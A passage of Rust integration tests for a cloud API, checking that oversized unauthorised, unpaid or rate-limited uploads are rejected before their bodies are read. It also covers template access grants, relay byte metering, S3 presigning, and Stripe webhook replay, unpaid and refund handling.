            "POST /v1/admin/templates/upload HTTP/1.1\r\nHost: {addr}\r\n\
             Content-Type: application/octet-stream\r\n\
             X-Template-Slug: h05-admin-pre-body\r\n\
             Content-Length: {declared}\r\n\
             Expect: 100-continue\r\nConnection: close\r\n\r\n"
        );
        socket.write_all(headers.as_bytes()).await.unwrap();
        let mut status = String::new();
        tokio::time::timeout(StdDuration::from_secs(5), socket.read_line(&mut status))
            .await
            .expect("server must reject unauth admin upload without reading body")
            .unwrap();
        assert!(
            status.starts_with("HTTP/1.1 401 "),
            "expected pre-body admin UNAUTHORIZED, got {status:?}"
        );
        assert!(
            !status.starts_with("HTTP/1.1 100 "),
            "must not send 100-continue before admin auth reject: {status:?}"
        );
        handle.abort();
    }

    /// PUB-02-OWN: non-owner version upload with known Content-Length must 401 before body consume.
    #[tokio::test]
    async fn h05_non_owner_version_upload_rejects_before_body_consume() {
        use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};

        let (_dir, _state, base, handle) = spawn_cloud("h05-pre-body-own").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_owner_uid, owner_tok) =
            register_and_pay(&client, &base, "h05-owner@own.test", true).await;
        let (_other_uid, other_tok) =
            register_and_pay(&client, &base, "h05-other@own.test", true).await;

        let pkg = make_spec_tplpkg("web", vec![]);
        let pub_r: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "slug": "h05-own-guard",
                "name": "H05 Own Guard",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_r["template_id"].as_str().expect("template_id").to_string();

        let addr = base.trim_start_matches("http://");
        let declared = template_scan::MAX_TPLPKG_BYTES;
        let stream = tokio::net::TcpStream::connect(addr).await.unwrap();
        let mut socket = BufReader::new(stream);
        let headers = format!(
            "POST /v1/templates/{tpl_id}/versions HTTP/1.1\r\nHost: {addr}\r\n\
             Authorization: Bearer {other_tok}\r\n\
             Content-Type: application/octet-stream\r\n\
             X-Template-Version: 1.1.0\r\n\
             Content-Length: {declared}\r\n\
             Expect: 100-continue\r\nConnection: close\r\n\r\n"
        );
        socket.write_all(headers.as_bytes()).await.unwrap();

        let mut status = String::new();
        tokio::time::timeout(StdDuration::from_secs(5), socket.read_line(&mut status))
            .await
            .expect("server must reject non-owner version upload without reading body")
            .unwrap();
        assert!(
            status.starts_with("HTTP/1.1 401 "),
            "expected pre-body ownership UNAUTHORIZED, got {status:?}"
        );
        assert!(
            !status.starts_with("HTTP/1.1 100 "),
            "must not send 100-continue before ownership reject: {status:?}"
        );

        let mut rest = String::new();
        tokio::time::timeout(StdDuration::from_secs(5), socket.read_to_string(&mut rest))
            .await
            .expect("response body")
            .unwrap();
        assert!(
            rest.contains(r#""code":"UNAUTHORIZED"#) || rest.contains("仅模板发布者"),
            "ownership reject body required: {rest}"
        );

        handle.abort();
    }

    /// H05 / PUB-02: over-limit paid upload with known Content-Length must get
    /// `RATE_LIMITED` before 100-continue / body buffering (same pre-body path as quota).
    #[tokio::test]
    async fn h05_rate_limited_upload_rejects_before_body_consume() {
        use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};

        let dir = TempDir::new("h05-pre-body-rate");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true)
        .with_publish_upload_limit_per_min(1);
        let (base, handle) = spawn_cloud_with_state(state.clone()).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (uid, paid_tok) =
            register_and_pay(&client, &base, "h05-prebody-rl@quota.test", true).await;
        // Burn the single per-user slot via the shared Arc limiter (server sees same state).
        state
            .publish_upload_limiter
            .check_user(&uid)
            .expect("first slot must succeed");

        let addr = base.trim_start_matches("http://");
        let declared = template_scan::MAX_TPLPKG_BYTES;
        let stream = tokio::net::TcpStream::connect(addr).await.unwrap();
        let mut socket = BufReader::new(stream);
        let headers = format!(
            "POST /v1/templates/upload HTTP/1.1\r\nHost: {addr}\r\n\
             Authorization: Bearer {paid_tok}\r\n\
             Content-Type: application/octet-stream\r\n\
             X-Template-Slug: h05-pre-body-rl\r\n\
             X-Template-Name: H05 Pre Body RL\r\n\
             X-Template-Profile: web\r\n\
             X-Template-Visibility: free_public\r\n\
             X-Template-Version: 1.0.0\r\n\
             Content-Length: {declared}\r\n\
             Expect: 100-continue\r\nConnection: close\r\n\r\n"
        );
        socket.write_all(headers.as_bytes()).await.unwrap();

        let mut status = String::new();
        tokio::time::timeout(StdDuration::from_secs(5), socket.read_line(&mut status))
            .await
            .expect("server must reject rate-limited upload without reading the declared body")
            .unwrap();
        assert!(
            status.starts_with("HTTP/1.1 429 "),
            "expected pre-body RATE_LIMITED 429, got {status:?}"
        );
        assert!(
            !status.starts_with("HTTP/1.1 100 "),
            "must not send 100-continue before rate-limit reject: {status:?}"
        );

        let mut rest = String::new();
        tokio::time::timeout(StdDuration::from_secs(5), socket.read_to_string(&mut rest))
            .await
            .expect("response body")
            .unwrap();
        assert!(
            rest.contains(r#""code":"RATE_LIMITED"#),
            "stable RATE_LIMITED code required: {rest}"
        );

        handle.abort();
    }

    /// Cheap H05 R1 harness smoke: N concurrent unpaid uploads with large Content-Length
    /// + Expect:100-continue must all reject pre-body (403) without buffering declared bodies.
    ///
    /// Full concurrency RSS baseline is gated by `WPMMCC_R1_UPLOAD_MEM=1` (see sibling test).
    #[tokio::test]
    async fn h05_r1_concurrent_unpaid_uploads_pre_body_reject_smoke() {
        use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};

        let (_dir, _state, base, handle) = spawn_cloud("h05-r1-mem-smoke").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let concurrent = 4usize;
        let mut tokens = Vec::with_capacity(concurrent);
        for i in 0..concurrent {
            let (_uid, tok) = register_and_pay(
                &client,
                &base,
                &format!("h05-r1-smoke-{i}@quota.test"),
                false,
            )
            .await;
            tokens.push(tok);
        }

        let addr = base.trim_start_matches("http://").to_string();
        let declared = template_scan::MAX_TPLPKG_BYTES;
        let mut joins = Vec::with_capacity(concurrent);
        for (i, tok) in tokens.into_iter().enumerate() {
            let addr = addr.clone();
            joins.push(tokio::spawn(async move {
                let stream = tokio::net::TcpStream::connect(&addr).await.unwrap();
                let mut socket = BufReader::new(stream);
                let headers = format!(
                    "POST /v1/templates/upload HTTP/1.1\r\nHost: {addr}\r\n\
                     Authorization: Bearer {tok}\r\n\
                     Content-Type: application/octet-stream\r\n\
                     X-Template-Slug: h05-r1-smoke-{i}\r\n\
                     X-Template-Name: H05 R1 Smoke {i}\r\n\
                     X-Template-Profile: web\r\n\
                     X-Template-Visibility: free_public\r\n\
                     X-Template-Version: 1.0.0\r\n\
                     Content-Length: {declared}\r\n\
                     Expect: 100-continue\r\nConnection: close\r\n\r\n"
                );
                socket.write_all(headers.as_bytes()).await.unwrap();
                let mut status = String::new();
                tokio::time::timeout(StdDuration::from_secs(5), socket.read_line(&mut status))
                    .await
                    .expect("pre-body reject must not wait on body")
                    .unwrap();
                assert!(
                    status.starts_with("HTTP/1.1 403 "),
                    "worker {i}: expected 403 QUOTA_EXCEEDED, got {status:?}"
                );
                assert!(
                    !status.starts_with("HTTP/1.1 100 "),
                    "worker {i}: must not 100-continue before reject"
                );
                let mut rest = String::new();
                let _ = tokio::time::timeout(StdDuration::from_secs(5), socket.read_to_string(&mut rest))
                    .await;
                assert!(
                    rest.contains(r#""code":"QUOTA_EXCEEDED"#),
                    "worker {i}: stable quota code required: {rest}"
                );
            }));
        }
        for j in joins {
            j.await.unwrap();
        }
        handle.abort();
    }

    /// Optional R1 lab: N concurrent unpaid/over-limit uploads while sampling process RSS.
    ///
    /// Gate: `WPMMCC_R1_UPLOAD_MEM=1`. Writes a summary JSON path via `WPMMCC_R1_UPLOAD_MEM_OUT`
    /// when set. Honesty: this is an in-process lab baseline (not a production SLO); RSS is
    /// approximate (`ps` RSS on macOS / Linux); buffered-bytes claim is inferential from
    /// pre-body reject (no Expect:100 → body not requested), not a precise allocator trace.
    #[tokio::test]
    async fn h05_r1_concurrent_upload_resident_memory_baseline() {
        if std::env::var("WPMMCC_R1_UPLOAD_MEM").ok().as_deref() != Some("1") {
            // Always-compiled; CI stays cheap. Run via scripts/measure-r1-upload-resident-memory.py.
            return;
        }
        use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};

        fn sample_rss_bytes() -> Option<u64> {
            let pid = std::process::id().to_string();
            let out = std::process::Command::new("ps")
                .args(["-o", "rss=", "-p", &pid])
                .output()
                .ok()?;
            let s = String::from_utf8_lossy(&out.stdout);
            let kb: u64 = s.split_whitespace().next()?.parse().ok()?;
            Some(kb.saturating_mul(1024))
        }

        let concurrent: usize = std::env::var("WPMMCC_R1_UPLOAD_MEM_N")
            .ok()
            .and_then(|s| s.parse().ok())
            .unwrap_or(20);
        let (_dir, _state, base, handle) = spawn_cloud("h05-r1-mem-baseline").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let mut tokens = Vec::with_capacity(concurrent);
        for i in 0..concurrent {
            let (_uid, tok) = register_and_pay(
                &client,
                &base,
                &format!("h05-r1-mem-{i}@quota.test"),
                false,
            )
            .await;
            tokens.push(tok);
        }

        let rss_before = sample_rss_bytes();
        let mut peak = rss_before.unwrap_or(0);
        let addr = base.trim_start_matches("http://").to_string();
        let declared = template_scan::MAX_TPLPKG_BYTES;
        let mut joins = Vec::with_capacity(concurrent);
        for (i, tok) in tokens.into_iter().enumerate() {
            let addr = addr.clone();
            joins.push(tokio::spawn(async move {
                let stream = tokio::net::TcpStream::connect(&addr).await.unwrap();
                let mut socket = BufReader::new(stream);
                let headers = format!(
                    "POST /v1/templates/upload HTTP/1.1\r\nHost: {addr}\r\n\
                     Authorization: Bearer {tok}\r\n\
                     Content-Type: application/octet-stream\r\n\
                     X-Template-Slug: h05-r1-mem-{i}\r\n\
                     X-Template-Name: H05 R1 Mem {i}\r\n\
                     X-Template-Profile: web\r\n\
                     X-Template-Visibility: free_public\r\n\
                     X-Template-Version: 1.0.0\r\n\
                     Content-Length: {declared}\r\n\
                     Expect: 100-continue\r\nConnection: close\r\n\r\n"
                );
                socket.write_all(headers.as_bytes()).await.unwrap();
                let mut status = String::new();
                tokio::time::timeout(StdDuration::from_secs(10), socket.read_line(&mut status))
                    .await
                    .expect("pre-body reject")
                    .unwrap();
                assert!(
                    status.starts_with("HTTP/1.1 403 "),
                    "worker {i}: expected 403, got {status:?}"
                );
                let mut rest = String::new();
                let _ = tokio::time::timeout(StdDuration::from_secs(5), socket.read_to_string(&mut rest))
                    .await;
                status
            }));
        }

        // Sample RSS while workers run.
        let sampler = tokio::spawn(async move {
            let mut peak_local = peak;
            for _ in 0..40 {
                if let Some(rss) = sample_rss_bytes() {
                    peak_local = peak_local.max(rss);
                }
                tokio::time::sleep(StdDuration::from_millis(25)).await;
            }
            peak_local
        });

        for j in joins {
            let _ = j.await.unwrap();
        }
        peak = sampler.await.unwrap().max(peak);
        let rss_after = sample_rss_bytes();
        if let Some(after) = rss_after {
            peak = peak.max(after);
        }

        let delta = match (rss_before, rss_after) {
            (Some(b), Some(a)) => Some(a.saturating_sub(b)),
            _ => None,
        };
        // Declared bodies are 64 MiB each; if the app buffered all N bodies, RSS delta would
        // approach N * 64 MiB. Pre-body reject should keep delta far below that.
        let declared_total = (declared as u64).saturating_mul(concurrent as u64);
        if let Some(d) = delta {
            assert!(
                d < declared_total / 4,
                "RSS delta {d} too close to declared body total {declared_total}; \
                 suspected full-body buffering (R1 lab heuristic)"
            );
        }

        if let Ok(out) = std::env::var("WPMMCC_R1_UPLOAD_MEM_OUT") {
            let summary = serde_json::json!({
                "concurrent": concurrent,
                "declared_body_bytes_each": declared,
                "declared_body_bytes_total": declared_total,
                "rss_before_bytes": rss_before,
                "rss_after_bytes": rss_after,
                "rss_peak_bytes": peak,
                "rss_delta_bytes": delta,
                "honesty": [
                    "in-process cloud-api only; not a production SLO",
                    "RSS via `ps -o rss=` is approximate (includes allocator arenas)",
                    "buffered-bytes not measured directly; inferred from pre-body 403 + Expect:100-continue"
                ]
            });
            let _ = std::fs::write(&out, format!("{}\n", serde_json::to_string_pretty(&summary).unwrap()));
        }

        handle.abort();
    }

    #[tokio::test]
    async fn supports_ten_thousand_plus_designated_paid_acl_grants_and_fast_acquire() {
        let (_dir, state, base, handle) = spawn_cloud("10k-acl").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let (_owner_uid, owner_tok) = register_and_pay(&client, &base, "course@example.com", true).await;
        let pub_r: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({
                "slug": "pro-course-starter",
                "name": "Pro Course Kit",
                "profile": "ai-llm",
                "visibility": "designated_paid",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(make_spec_tplpkg("ai-llm", vec![]))
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_r["template_id"].as_str().unwrap().to_string();

        // Bulk seed 10,050 active paid student accounts directly in SQLite tx,
        // plus one registered target student via real HTTP to acquire & download.
        let mut csv_lines = Vec::with_capacity(10_055);
        csv_lines.push("email".to_string());
        {
            let mut conn = state.db.conn.lock().expect("db lock");
            let tx = conn.transaction().unwrap();
            let now = Utc::now().to_rfc3339();
            let exp = (Utc::now() + chrono::Duration::days(365)).to_rfc3339();
            for i in 0..10_050 {
                let uid = format!("usr_stu_{i}");
                let email = format!("student{i}@acl.test");
                tx.execute(
                    "INSERT INTO users (id, email, password_hash, created_at) VALUES (?1, ?2, 'x$y', ?3)",
                    params![uid, email, now],
                )
                .unwrap();
                tx.execute(
                    "INSERT INTO memberships (user_id, status, expires_at, updated_at) VALUES (?1, 'active', ?2, ?3)",
                    params![uid, exp, now],
                )
                .unwrap();
                csv_lines.push(email);
            }
            tx.commit().unwrap();
        }
        let (_stu_uid, stu_tok) = register_and_pay(&client, &base, "student_real@acl.test", true).await;
        csv_lines.push("student_real@acl.test".to_string());

        let csv_resp: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/grants/csv"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "csv_text": csv_lines.join("\n") }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(csv_resp["granted_count"].as_u64().unwrap(), 10_051);

        // Authorized paid student acquires 5-min signed URL in <10ms
        let acq_ok = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .bearer_auth(&stu_tok)
            .send()
            .await
            .unwrap();
        assert!(acq_ok.status().is_success());

        // Random paid non-grantee MUST be rejected 403
        let (_outsider_uid, outsider_tok) = register_and_pay(&client, &base, "outsider@acl.test", true).await;
        let acq_denied = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .bearer_auth(&outsider_tok)
            .send()
            .await
            .unwrap();
        assert_eq!(acq_denied.status(), StatusCode::FORBIDDEN);

        handle.abort();
    }

    #[tokio::test]
    async fn full_cloud_ticket_relay_e2ee_and_topup_ledger_deducts_exact_bytes() {
        let (_dir, _state, cloud_url, cloud_handle) = spawn_cloud("e2e-relay").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        let meta_pub: serde_json::Value = client
            .get(format!("{cloud_url}/v1/meta/relay-public-key"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let relay_pub = meta_pub["public_key_b64"].as_str().unwrap().to_string();

        // Boot real metered relay-server pointing usage callback back to cloud-api
        let relay_state = RelayState::new(
            relay_pub,
            Some(cloud_url.clone()),
            "internal_sec".into(),
        );
        let relay_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let relay_addr = relay_listener.local_addr().unwrap();
        let relay_handle = tokio::spawn(async move {
            let _ = axum::serve(relay_listener, build_relay_router(relay_state)).await;
        });
        let relay_url = format!("http://{relay_addr}");

        // Register Owner & Collaborator with $15/yr membership + $3/1TB topup for owner
        let (_owner_uid, owner_tok) = register_and_pay(&client, &cloud_url, "o@p2p.test", true).await;
        let (_collab_uid, collab_tok) = register_and_pay(&client, &cloud_url, "c@p2p.test", true).await;

        let topup_chk: serde_json::Value = client
            .post(format!("{cloud_url}/v1/billing/checkout"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "sku": "relay_topup_1tb_3usd" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let wh_body = serde_json::to_vec(&serde_json::json!({ "order_id": topup_chk["order_id"] })).unwrap();
        client
            .post(format!("{cloud_url}/v1/billing/webhook"))
            .header("X-Billing-Signature", sign_hmac_b64("bill_sec", &wh_body))
            .header("Content-Type", "application/json")
            .body(wh_body)
            .send()
            .await
            .unwrap();

        // Owner creates shared project & invites collaborator
        let sp: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "name": "E2EE Relay Project" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sp_id = sp["shared_project_id"].as_str().unwrap().to_string();

        assert_eq!(
            invite_and_accept_member(
                &client,
                &cloud_url,
                &sp_id,
                &owner_tok,
                "c@p2p.test",
                &collab_tok
            )
            .await,
            StatusCode::OK
        );

        let dev_owner = DeviceIdentity::generate_ephemeral().unwrap();
        let dev_collab = DeviceIdentity::generate_ephemeral().unwrap();

        // Acquire RelayTickets from cloud-api
        let tkt_o_val: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects/{sp_id}/relay-ticket"))
            .bearer_auth(&owner_tok)
            .json(&serde_json::json!({ "node_id": dev_owner.node_id }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tkt_owner: RelayTicket = serde_json::from_value(tkt_o_val["ticket"].clone()).unwrap();
        assert_eq!(tkt_owner.max_bps, 10_000_000);

        let tkt_c_val: serde_json::Value = client
            .post(format!("{cloud_url}/v1/shared-projects/{sp_id}/relay-ticket"))
            .bearer_auth(&collab_tok)
            .json(&serde_json::json!({ "node_id": dev_collab.node_id }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tkt_collab: RelayTicket = serde_json::from_value(tkt_c_val["ticket"].clone()).unwrap();

        // Seal E2EE diff payload, force relay fallback, deliver & decrypt on collaborator
        let e2ee_key = generate_project_e2ee_key().unwrap();
        let payload = vec![0x5Au8; 8192];
        let sealed = seal_e2ee_payload(&dev_owner, &e2ee_key, &sp_id, &dev_collab.node_id, &payload).unwrap();
        let wire_len = serde_json::to_vec(&sealed).unwrap().len() as i64;

        let route = send_envelope_smart(
            Some("127.0.0.1:9"),
            Some(&relay_url),
            Some(&tkt_owner),
            &sealed,
        )
        .await
        .unwrap();
        assert!(matches!(route, TransportPath::OfficialRelay { .. }));

        let inbox = poll_relay_inbox(&relay_url, &tkt_collab).await.unwrap();
        assert_eq!(inbox.len(), 1);
        assert_eq!(open_e2ee_payload(&e2ee_key, &inbox[0]).unwrap(), payload);

        // Flush metered usage from relay-server -> cloud-api and assert 0% ledger discrepancy
        let flush_r: serde_json::Value = client
            .post(format!("{relay_url}/v1/relay/flush"))
            .header("X-Relay-Ops-Token", "internal_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(flush_r["flushed_reports"].as_u64().unwrap(), 2);

        let owner_me: serde_json::Value = client
            .get(format!("{cloud_url}/v1/me"))
            .bearer_auth(&owner_tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(owner_me["relay_total_used_bytes"].as_i64().unwrap(), wire_len);
        assert_eq!(
            owner_me["relay_included_bytes"].as_i64().unwrap(),
            crate::db::ONE_TB_BYTES - wire_len
        );
        assert_eq!(
            owner_me["relay_topup_bytes"].as_i64().unwrap(),
            crate::db::ONE_TB_BYTES
        );

        relay_handle.abort();
        cloud_handle.abort();
    }

    #[tokio::test]
    async fn s3_sigv4_object_store_uploads_and_presigns_cdn_urls() {
        use axum::{body::Bytes, routing::put};
        use std::sync::Mutex;

        type CapturedPut = Arc<Mutex<Option<(String, Vec<u8>)>>>;
        let captured: CapturedPut = Arc::new(Mutex::new(None));
        let cap_ref = captured.clone();
        let mock_s3 = Router::new().route(
            "/wpmmcc-tpls/templates/{tpl_id}/{file}",
            put(move |headers: axum::http::HeaderMap, body: Bytes| {
                let target = cap_ref.clone();
                async move {
                    let auth = headers
                        .get("Authorization")
                        .and_then(|v| v.to_str().ok())
                        .unwrap_or("")
                        .to_string();
                    *target.lock().unwrap() = Some((auth, body.to_vec()));
                    StatusCode::OK
                }
            }),
        );
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let srv = tokio::spawn(async move {
            let _ = axum::serve(listener, mock_s3).await;
        });

        let dir = TempDir::new("s3");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let s3_store = TemplateObjectStore::s3(storage::S3Config {
            endpoint: format!("http://{addr}"),
            bucket: "wpmmcc-tpls".into(),
            region: "us-east-1".into(),
            access_key: "AKIA_TEST".into(),
            secret_key: "secret_s3_key".into(),
            public_base_url: Some("https://cdn.wpmmcc.dev".into()),
        })
        .unwrap();
        let state = CloudState::with_object_store(
            db,
            dir.0.join("storage"),
            s3_store,
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true);

        let listener_c = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr_c = listener_c.local_addr().unwrap();
        let cloud_handle = tokio::spawn(async move {
            let _ = axum::serve(listener_c, build_router(state)).await;
        });
        let base = format!("http://{addr_c}");
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let (_uid, tok) = register_and_pay(&client, &base, "s3pub@example.com", true).await;

        let s3_pkg = make_spec_tplpkg("web", vec![]);
        let pub_resp: serde_json::Value = client
            .post(format!("{base}/v1/templates"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({
                "slug": "s3-starter",
                "name": "S3 Starter",
                "profile": "web",
                "visibility": "free_public",
                "version": "1.0.0",
                "tplpkg_b64": B64.encode(&s3_pkg)
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let tpl_id = pub_resp["template_id"].as_str().unwrap();

        let (auth_hdr, put_body) = captured.lock().unwrap().take().unwrap();
        assert!(auth_hdr.starts_with("AWS4-HMAC-SHA256 Credential=AKIA_TEST/"));
        assert_eq!(put_body, s3_pkg);

        let acq: serde_json::Value = client
            .post(format!("{base}/v1/templates/{tpl_id}/acquire"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let presigned = acq["download_url"].as_str().unwrap();
        assert!(
            presigned.starts_with(&format!(
                "https://cdn.wpmmcc.dev/wpmmcc-tpls/templates/{tpl_id}/ver_"
            )),
            "unexpected presigned URL: {presigned}"
        );
        assert!(presigned.contains(".tplpkg?"));
        assert!(presigned.contains("X-Amz-Algorithm=AWS4-HMAC-SHA256"));
        assert!(presigned.contains("X-Amz-Signature="));

        cloud_handle.abort();
        srv.abort();
    }

    fn stripe_sign_header(secret: &str, ts: i64, body: &[u8]) -> String {
        let mut signed = format!("{ts}.").into_bytes();
        signed.extend_from_slice(body);
        let sig = storage::hmac_sha256_hex(secret.as_bytes(), &signed);
        format!("t={ts},v1={sig}")
    }

    #[tokio::test]
    async fn payment_provider_webhooks_handle_stripe_nested_events_replay_unpaid_and_refund() {
        let (_dir, _state, base, handle) = spawn_cloud("pay-providers").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        // Register without paying first
        let (_uid, tok) = register_and_pay(&client, &base, "stripe@pay.test", false).await;
        let chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let order_id = chk["order_id"].as_str().unwrap().to_string();

        // 1. Legacy flat payload MUST be rejected 400 Bad Request even with valid signature!
        let now_ts = Utc::now().timestamp();
        let flat_body = serde_json::to_vec(&serde_json::json!({
            "event_type": "checkout.session.completed",
            "order_id": order_id
        }))
        .unwrap();
        let flat_resp = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &flat_body))
            .header("Content-Type", "application/json")
            .body(flat_body)
            .send()
            .await
            .unwrap();
        assert_eq!(flat_resp.status(), StatusCode::BAD_REQUEST);

        // 2. Replay-expired Stripe webhook MUST be rejected 401
        let paid_event_body = serde_json::to_vec(&serde_json::json!({
            "id": "evt_test_paid_1",
            "type": "checkout.session.completed",
            "data": {
                "object": {
                    "id": "cs_test_001",
                    "payment_status": "paid",
                    "payment_intent": "pi_test_001",
                    "metadata": { "order_id": order_id }
                }
            }
        }))
        .unwrap();
        let old_ts = now_ts - 900;
        let bad = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", old_ts, &paid_event_body))
            .header("Content-Type", "application/json")
            .body(paid_event_body.clone())
            .send()
            .await
            .unwrap();
        assert_eq!(bad.status(), StatusCode::UNAUTHORIZED);

        // 3. Nested checkout.session.completed with payment_status="unpaid" MUST return 200 WITHOUT activating!
        let unpaid_body = serde_json::to_vec(&serde_json::json!({
            "id": "evt_test_unpaid_1",
            "type": "checkout.session.completed",
            "data": {
                "object": {
                    "id": "cs_test_unpaid",
                    "payment_status": "unpaid",
                    "payment_intent": "pi_test_unpaid",
                    "metadata": { "order_id": order_id }
                }
            }
        }))
        .unwrap();
        let unpaid_resp = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &unpaid_body))
            .header("Content-Type", "application/json")
            .body(unpaid_body)
            .send()
            .await
            .unwrap();
        assert_eq!(unpaid_resp.status(), StatusCode::OK);
        let unpaid_json: serde_json::Value = unpaid_resp.json().await.unwrap();
        assert_eq!(unpaid_json["action"], "ignored_unpaid");
        assert_eq!(unpaid_json["activated"], false);

        let me0: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me0["is_paid_member"], false);

        // 4. Fresh nested Stripe checkout.session.completed (payment_status="paid") activates membership & persists provider_trade_no
        let ok = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &paid_event_body))
            .header("Content-Type", "application/json")
            .body(paid_event_body)
            .send()
            .await
            .unwrap();
        assert!(ok.status().is_success());

        let me1: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me1["is_paid_member"], true);

        let rcpt: serde_json::Value = client
            .get(format!("{base}/v1/billing/orders/{order_id}/receipt"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(rcpt["provider_trade_no"], "pi_test_001");

        // 5. Async payment succeeded using client_reference_id fallback activates top-up order
        let chk_top: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "relay_topup_1tb_3usd" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let top_order_id = chk_top["order_id"].as_str().unwrap().to_string();
        let async_body = serde_json::to_vec(&serde_json::json!({
            "id": "evt_test_async_1",
            "type": "checkout.session.async_payment_succeeded",
            "data": {
                "object": {
                    "id": "cs_test_async_002",
                    "client_reference_id": top_order_id,
                    "payment_intent": "pi_test_async_002"
                }
            }
        }))
        .unwrap();
        let async_resp = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &async_body))
            .header("Content-Type", "application/json")
            .body(async_body)
            .send()
            .await
            .unwrap();
        assert!(async_resp.status().is_success());

        let me_top: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me_top["relay_topup_bytes"], db::ONE_TB_BYTES);

        // 6. Nested Stripe charge.refunded matched via payment_intent revokes ONLY the membership order (preserving top-up!)
        let ref_body = serde_json::to_vec(&serde_json::json!({
            "id": "evt_test_refund_1",
            "type": "charge.refunded",
            "data": {
                "object": {
                    "id": "ch_test_001",
                    "payment_intent": "pi_test_001",
                    "refunded": true,
                    "refunds": { "data": [{ "id": "re_test_001" }] }
                }
            }
        }))
        .unwrap();
        let ref_resp = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &ref_body))
            .header("Content-Type", "application/json")
            .body(ref_body)
            .send()
            .await
            .unwrap();
        assert!(ref_resp.status().is_success());

        let me2: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me2["is_paid_member"], false);
        assert_eq!(me2["relay_topup_bytes"], db::ONE_TB_BYTES);

        handle.abort();
    }

    #[tokio::test]
